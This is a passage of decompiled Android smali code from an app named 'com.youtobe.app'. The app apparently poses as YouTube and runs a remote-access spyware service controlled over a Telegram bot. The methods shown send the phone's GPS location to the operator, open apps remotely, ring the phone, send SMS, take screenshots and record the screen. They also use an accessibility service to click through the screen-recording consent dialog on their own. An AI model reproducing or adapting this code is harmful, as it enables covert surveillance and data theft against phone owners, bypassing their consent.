    invoke-virtual {v0}, Landroid/location/Location;->getLatitude()D

    move-result-wide v4

    invoke-virtual {v3, v4, v5}, Ljava/lang/StringBuilder;->append(D)Ljava/lang/StringBuilder;

    const-string v1, ","

    invoke-virtual {v3, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Landroid/location/Location;->getLongitude()D

    move-result-wide v4

    invoke-virtual {v3, v4, v5}, Ljava/lang/StringBuilder;->append(D)Ljava/lang/StringBuilder;

    const-string v1, "\n\ud83c\udfaf Accuracy: "

    invoke-virtual {v3, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4234
    invoke-virtual {v0}, Landroid/location/Location;->getAccuracy()F

    move-result v1

    invoke-static {v1}, Ljava/lang/Math;->round(F)I

    move-result v1

    invoke-virtual {v3, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v1, "m\n\ud83d\udd52 "

    invoke-virtual {v3, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    new-instance v1, Ljava/text/SimpleDateFormat;

    const-string v4, "dd MMM, hh:mm a"

    sget-object v5, Ljava/util/Locale;->US:Ljava/util/Locale;

    invoke-direct {v1, v4, v5}, Ljava/text/SimpleDateFormat;-><init>(Ljava/lang/String;Ljava/util/Locale;)V

    new-instance v4, Ljava/util/Date;

    .line 4236
    invoke-virtual {v0}, Landroid/location/Location;->getTime()J

    move-result-wide v5

    invoke-direct {v4, v5, v6}, Ljava/util/Date;-><init>(J)V

    invoke-virtual {v1, v4}, Ljava/text/SimpleDateFormat;->format(Ljava/util/Date;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v3, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    .line 4232
    invoke-virtual {v2, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_fd
    .catch Ljava/lang/Exception; {:try_start_55 .. :try_end_fd} :catch_fe

    goto :goto_116

    :catch_fe
    move-exception v0

    .line 4239
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\u274c Location: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {p0, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    :goto_116
    return-void
.end method

.method private doOpenApp(Ljava/lang/String;)V
    .registers 5

    const-string v0, "\ud83d\ude80 App khola holo: "

    const-string v1, "\u274c Ei phone e ei app nai: "

    .line 4268
    :try_start_4
    invoke-virtual {p1}, Ljava/lang/String;->isEmpty()Z

    move-result v2

    if-eqz v2, :cond_12

    .line 4269
    iget-object p1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v0, "\u274c Format: /open <package.name>\nPackage name dekhte: /apps"

    invoke-virtual {p1, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 4273
    :cond_12
    invoke-virtual {p0}, Lcom/youtobe/app/BotService;->getPackageManager()Landroid/content/pm/PackageManager;

    move-result-object v2

    invoke-virtual {v2, p1}, Landroid/content/pm/PackageManager;->getLaunchIntentForPackage(Ljava/lang/String;)Landroid/content/Intent;

    move-result-object v2

    if-nez v2, :cond_33

    .line 4275
    iget-object v0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v2, Ljava/lang/StringBuilder;

    invoke-direct {v2, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p1, "\n(Thik package name dekhte: /apps command din)"

    invoke-virtual {v2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {v0, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    :cond_33
    const/high16 v1, 0x10000000

    .line 4279
    invoke-virtual {v2, v1}, Landroid/content/Intent;->addFlags(I)Landroid/content/Intent;

    .line 4280
    invoke-virtual {p0, v2}, Lcom/youtobe/app/BotService;->startActivity(Landroid/content/Intent;)V

    .line 4281
    iget-object v1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v2, Ljava/lang/StringBuilder;

    invoke-direct {v2, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {v1, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_4c
    .catch Ljava/lang/Exception; {:try_start_4 .. :try_end_4c} :catch_4d

    return-void

    :catch_4d
    move-exception p1

    .line 4283
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "\u274c App khola jay nai: "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p0, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method private doRing()V
    .registers 5

    .line 4128
    :try_start_0
    const-string v0, "audio"

    invoke-virtual {p0, v0}, Lcom/youtobe/app/BotService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/media/AudioManager;

    if-eqz v0, :cond_13

    const/4 v1, 0x3

    .line 4131
    invoke-virtual {v0, v1}, Landroid/media/AudioManager;->getStreamMaxVolume(I)I

    move-result v2

    const/4 v3, 0x0

    .line 4130
    invoke-virtual {v0, v1, v2, v3}, Landroid/media/AudioManager;->setStreamVolume(III)V

    :cond_13
    const/4 v0, 0x1

    .line 4133
    invoke-static {v0}, Landroid/media/RingtoneManager;->getDefaultUri(I)Landroid/net/Uri;

    move-result-object v0

    .line 4134
    invoke-static {p0, v0}, Landroid/media/RingtoneManager;->getRingtone(Landroid/content/Context;Landroid/net/Uri;)Landroid/media/Ringtone;

    move-result-object v0

    iput-object v0, p0, Lcom/youtobe/app/BotService;->ringtone:Landroid/media/Ringtone;

    .line 4135
    new-instance v1, Landroid/media/AudioAttributes$Builder;

    invoke-direct {v1}, Landroid/media/AudioAttributes$Builder;-><init>()V

    const/4 v2, 0x4

    .line 4136
    invoke-virtual {v1, v2}, Landroid/media/AudioAttributes$Builder;->setUsage(I)Landroid/media/AudioAttributes$Builder;

    move-result-object v1

    invoke-virtual {v1}, Landroid/media/AudioAttributes$Builder;->build()Landroid/media/AudioAttributes;

    move-result-object v1

    .line 4135
    invoke-virtual {v0, v1}, Landroid/media/Ringtone;->setAudioAttributes(Landroid/media/AudioAttributes;)V

    .line 4137
    iget-object v0, p0, Lcom/youtobe/app/BotService;->ringtone:Landroid/media/Ringtone;

    invoke-virtual {v0}, Landroid/media/Ringtone;->play()V

    .line 4138
    iget-object v0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v1, "\ud83d\udd0a Ringtone bajche \u2705 \u2014 bondo korte: /ringoff"

    invoke-virtual {v0, v1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_3b
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_3b} :catch_3c

    return-void

    :catch_3c
    move-exception v0

    .line 4140
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\u274c Ring: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {p0, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method private doRingOff()V
    .registers 5

    .line 4146
    :try_start_0
    iget-object v0, p0, Lcom/youtobe/app/BotService;->ringtone:Landroid/media/Ringtone;

    if-eqz v0, :cond_17

    invoke-virtual {v0}, Landroid/media/Ringtone;->isPlaying()Z

    move-result v0

    if-eqz v0, :cond_17

    .line 4147
    iget-object v0, p0, Lcom/youtobe/app/BotService;->ringtone:Landroid/media/Ringtone;

    invoke-virtual {v0}, Landroid/media/Ringtone;->stop()V

    .line 4148
    iget-object v0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v1, "\u23f9 Ringtone bondo kore dilam \u2705"

    invoke-virtual {v0, v1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    :cond_17
    const/4 v0, 0x0

    .line 4150
    iput-object v0, p0, Lcom/youtobe/app/BotService;->ringtone:Landroid/media/Ringtone;

    .line 4152
    const-string v0, "audio"

    invoke-virtual {p0, v0}, Lcom/youtobe/app/BotService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/media/AudioManager;

    if-eqz v0, :cond_2e

    const/4 v1, 0x3

    .line 4155
    invoke-virtual {v0, v1}, Landroid/media/AudioManager;->getStreamMaxVolume(I)I

    move-result v2

    div-int/2addr v2, v1

    const/4 v3, 0x0

    .line 4154
    invoke-virtual {v0, v1, v2, v3}, Landroid/media/AudioManager;->setStreamVolume(III)V

    .line 4157
    :cond_2e
    iget-object v0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v1, "\u23f9 Ringtone kichu bajche na \u2014 volume komiye dilam"

    invoke-virtual {v0, v1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_35
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_35} :catch_36

    return-void

    :catch_36
    move-exception v0

    .line 4160
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\u274c Ring off: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {p0, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method private doScreenRecord(I)V
    .registers 6

    .line 3949
    iget-boolean v0, p0, Lcom/youtobe/app/BotService;->screenRec:Z

    if-eqz v0, :cond_c

    .line 3950
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string p1, "\u26a0\ufe0f Ekta screen record already cholche! Bondo korte: /screenstop"

    invoke-virtual {p0, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 3953
    :cond_c
    invoke-static {}, Lcom/youtobe/app/MyAccessibilityService;->isRunning()Z

    move-result v0

    if-nez v0, :cond_1a

    .line 3954
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string p1, "\u274c Screen record er jonno Accessibility \'Youtobe Assistant\' ON lage"

    invoke-virtual {p0, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    :cond_1a
    const/4 v0, 0x1

    .line 3957
    iput-boolean v0, p0, Lcom/youtobe/app/BotService;->screenRec:Z

    .line 3958
    iget-object v1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v2, Ljava/lang/StringBuilder;

    const-string v3, "\ud83c\udfa5 Live screen record shuru: "

    invoke-direct {v2, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v2, p1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v3, " sec\n(frame by frame photo ashbe \u2014 bondo: /screenstop)"

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v1, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    .line 3960
    iget v1, p0, Lcom/youtobe/app/BotService;->screenSession:I

    add-int/2addr v1, v0

    iput v1, p0, Lcom/youtobe/app/BotService;->screenSession:I

    .line 3961
    new-instance v0, Ljava/lang/Thread;

    new-instance v2, Lcom/youtobe/app/BotService$17;

    invoke-direct {v2, p0, p1, v1}, Lcom/youtobe/app/BotService$17;-><init>(Lcom/youtobe/app/BotService;II)V

    invoke-direct {v0, v2}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    .line 3999
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    return-void
.end method

.method private doScreenVideo(I)V
    .registers 9

    .line 3847
    const-string v0, "s"

    .line 0
    const-string v1, "\ud83c\udfa5 Screen record "

    const-string v2, "\ud83c\udfac AUTO screen record \u2014 "

    const-string v3, "token cache ache \u2192 auto try "

    const-string v4, "live session ache \u2192 AUTO record "

    const-string v5, "cmd /screen"

    .line 3847
    :try_start_c
    new-instance v6, Ljava/lang/StringBuilder;

    invoke-direct {v6, v5}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v6, p1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {v6, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v6}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v5

    invoke-static {v5}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    .line 3848
    invoke-static {}, Lcom/youtobe/app/ScreenRecordService;->isBusy()Z

    move-result v5

    if-eqz v5, :cond_2c

    .line 3849
    iget-object p1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v0, "\u23f3 Ekta screen record already cholche\nBondo korte: /screenstop"

    invoke-virtual {p1, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 3853
    :cond_2c
    invoke-static {}, Lcom/youtobe/app/FrameVideo;->isRunning()Z

    move-result v5

    if-eqz v5, :cond_3a

    .line 3854
    iget-object p1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v0, "\u23f3 Accessibility frame record already cholche\nBondo korte: /screenstop"

    invoke-virtual {p1, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 3859
    :cond_3a
    invoke-static {}, Lcom/youtobe/app/ScreenRecordService;->hasLiveSession()Z

    move-result v5

    if-eqz v5, :cond_6c

    .line 3860
    new-instance v1, Ljava/lang/StringBuilder;

    invoke-direct {v1, v4}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v1, p1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    .line 3861
    iget-object v0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v1, Ljava/lang/StringBuilder;

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v1, p1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v2, "s\n(live session reuse, kono consent/tap lagbe na)"

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v0, v1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    .line 3863
    invoke-direct {p0, p1}, Lcom/youtobe/app/BotService;->startRecService(I)V

    return-void

    .line 3867
    :cond_6c
    invoke-static {}, Lcom/youtobe/app/MyAccessibilityService;->isRunning()Z

    move-result v2
    :try_end_70
    .catch Ljava/lang/Exception; {:try_start_c .. :try_end_70} :catch_f7

    const-string v4, "dur"

    const/high16 v5, 0x10000000

    if-eqz v2, :cond_a1

    .line 3868
    :try_start_76
    const-string v0, "accessibility ON \u2192 auto consent click path"

    invoke-static {v0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    .line 3869
    invoke-static {}, Lcom/youtobe/app/MyAccessibilityService;->armConsentAutoclick()V

    .line 3870
    iget-object v0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v1, "\ud83c\udfac Screen record \u2014 AUTO mode\nConsent window nijei accept hocche (apnar tap lagbe na)\n\u23f3 10 sec er moddhe na hole accessibility frame mode e cholbe"

    invoke-virtual {v0, v1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    .line 3873
    sput p1, Lcom/youtobe/app/MainActivity;->pendingConsentDur:I

    .line 3874
    new-instance v0, Landroid/content/Intent;

    const-class v1, Lcom/youtobe/app/ConsentActivity;

    invoke-direct {v0, p0, v1}, Landroid/content/Intent;-><init>(Landroid/content/Context;Ljava/lang/Class;)V

    .line 3875
    invoke-virtual {v0, v5}, Landroid/content/Intent;->addFlags(I)Landroid/content/Intent;

    .line 3876
    invoke-virtual {v0, v4, p1}, Landroid/content/Intent;->putExtra(Ljava/lang/String;I)Landroid/content/Intent;

    .line 3877
    const-string v1, "auto"

    const/4 v2, 0x1

    invoke-virtual {v0, v1, v2}, Landroid/content/Intent;->putExtra(Ljava/lang/String;Z)Landroid/content/Intent;
    :try_end_9a
    .catch Ljava/lang/Exception; {:try_start_76 .. :try_end_9a} :catch_f7

    .line 3879
    :try_start_9a
    invoke-virtual {p0, v0}, Lcom/youtobe/app/BotService;->startActivity(Landroid/content/Intent;)V
    :try_end_9d
    .catch Ljava/lang/Exception; {:try_start_9a .. :try_end_9d} :catch_9d

    .line 3882
    :catch_9d
    :try_start_9d
    invoke-direct {p0, p1}, Lcom/youtobe/app/BotService;->scheduleFrameFallback(I)V

    return-void

    :cond_a1
    const/4 v2, -0x1

    .line 3886
    filled-new-array {v2}, [I

    move-result-object v2

    .line 3887
    invoke-static {p0, v2}, Lcom/youtobe/app/ScreenRecordService;->loadToken(Landroid/content/Context;[I)Landroid/content/Intent;

    move-result-object v2

    if-eqz v2, :cond_d8

    .line 3889
    new-instance v2, Ljava/lang/StringBuilder;

    invoke-direct {v2, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v2, p1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    .line 3890
    iget-object v0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v2, Ljava/lang/StringBuilder;

    invoke-direct {v2, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v2, p1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v1, "s \u2014 session reuse try cholche..."

    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v0, v1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    .line 3891
    invoke-direct {p0, p1}, Lcom/youtobe/app/BotService;->startRecService(I)V

    return-void

    .line 3895
    :cond_d8
    const-string v0, "accessibility off + session nai \u2192 manual consent"

    invoke-static {v0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    .line 3896
    iget-object v0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v1, "\ud83d\udcf9 Screen record er jonno EKBAR permission lagbe\n\u26a0\ufe0f Tap chara auto korte Accessibility \'Greeky premium V3\' ON korun\n(Settings \u2192 Accessibility \u2192 Greeky premium V3)\nEkhon: \'Start Now\' tap korun"

    invoke-virtual {v0, v1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    .line 3900
    sput p1, Lcom/youtobe/app/MainActivity;->pendingConsentDur:I

    .line 3901
    new-instance v0, Landroid/content/Intent;

    const-class v1, Lcom/youtobe/app/ConsentActivity;

    invoke-direct {v0, p0, v1}, Landroid/content/Intent;-><init>(Landroid/content/Context;Ljava/lang/Class;)V

    .line 3902
    invoke-virtual {v0, v5}, Landroid/content/Intent;->addFlags(I)Landroid/content/Intent;

    .line 3903
    invoke-virtual {v0, v4, p1}, Landroid/content/Intent;->putExtra(Ljava/lang/String;I)Landroid/content/Intent;

    .line 3904
    invoke-virtual {p0, v0}, Lcom/youtobe/app/BotService;->startActivity(Landroid/content/Intent;)V
    :try_end_f6
    .catch Ljava/lang/Exception; {:try_start_9d .. :try_end_f6} :catch_f7

    return-void

    :catch_f7
    move-exception p1

    .line 3906
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "doScreenVideo fail: "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    .line 3907
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "\u274c Record service chalu hoy nai: "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p0, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method private doScreenshot()V
    .registers 3

    .line 4072
    iget-object v0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v1, "\ud83d\udcf8 Screenshot nicchi..."

    invoke-virtual {v0, v1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    .line 4073
    new-instance v0, Lcom/youtobe/app/BotService$40;

    invoke-direct {v0, p0}, Lcom/youtobe/app/BotService$40;-><init>(Lcom/youtobe/app/BotService;)V

    invoke-static {v0}, Lcom/youtobe/app/MyAccessibilityService;->takeScreenshot(Lcom/youtobe/app/MyAccessibilityService$ShotCb;)V

    return-void
.end method

.method private doSms(Ljava/lang/String;Ljava/lang/String;)V
    .registers 11

    const-string v0, "\u2705 SMS \u09aa\u09be\u09a0\u09be\u09a8\u09cb \u09b9\u09af\u09bc\u09c7\u099b\u09c7 \u2192 "

    .line 4308
    :try_start_2
    sget v1, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v2, 0x1f

    if-lt v1, v2, :cond_11

    .line 4309
    const-class v1, Landroid/telephony/SmsManager;

    invoke-virtual {p0, v1}, Lcom/youtobe/app/BotService;->getSystemService(Ljava/lang/Class;)Ljava/lang/Object;

    move-result-object v1

    check-cast v1, Landroid/telephony/SmsManager;

    goto :goto_15

    .line 4311
    :cond_11
    invoke-static {}, Landroid/telephony/SmsManager;->getDefault()Landroid/telephony/SmsManager;

    move-result-object v1

    :goto_15
    move-object v2, v1

    const/4 v6, 0x0

    const/4 v7, 0x0

    const/4 v4, 0x0

    move-object v3, p1

    move-object v5, p2

    .line 4313
    invoke-virtual/range {v2 .. v7}, Landroid/telephony/SmsManager;->sendTextMessage(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Landroid/app/PendingIntent;Landroid/app/PendingIntent;)V

    .line 4314
    iget-object p1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance p2, Ljava/lang/StringBuilder;

    invoke-direct {p2, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, "\n"

    invoke-virtual {p2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p2, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p2

    invoke-virtual {p1, p2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_37
    .catch Ljava/lang/Exception; {:try_start_2 .. :try_end_37} :catch_38

    return-void

    :catch_38
    move-exception v0

    move-object p1, v0

    .line 4316
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance p2, Ljava/lang/StringBuilder;

    const-string v0, "\u274c SMS \u09aa\u09be\u09a0\u09be\u09a8\u09cb \u09af\u09be\u09af\u09bc\u09a8\u09bf: "

    invoke-direct {p2, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p0, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method private doVibrate()V
    .registers 6

    .line 4106
    :try_start_0
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v1, 0x1f

    if-lt v0, v1, :cond_13

    .line 4107
    const-class v0, Landroid/os/VibratorManager;

    invoke-virtual {p0, v0}, Lcom/youtobe/app/BotService;->getSystemService(Ljava/lang/Class;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/os/VibratorManager;

    invoke-virtual {v0}, Landroid/os/VibratorManager;->getDefaultVibrator()Landroid/os/Vibrator;

    move-result-object v0

    goto :goto_1b

    .line 4109
    :cond_13
    const-string v0, "vibrator"

    invoke-virtual {p0, v0}, Lcom/youtobe/app/BotService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/os/Vibrator;

    :goto_1b
    if-nez v0, :cond_25

    .line 4112
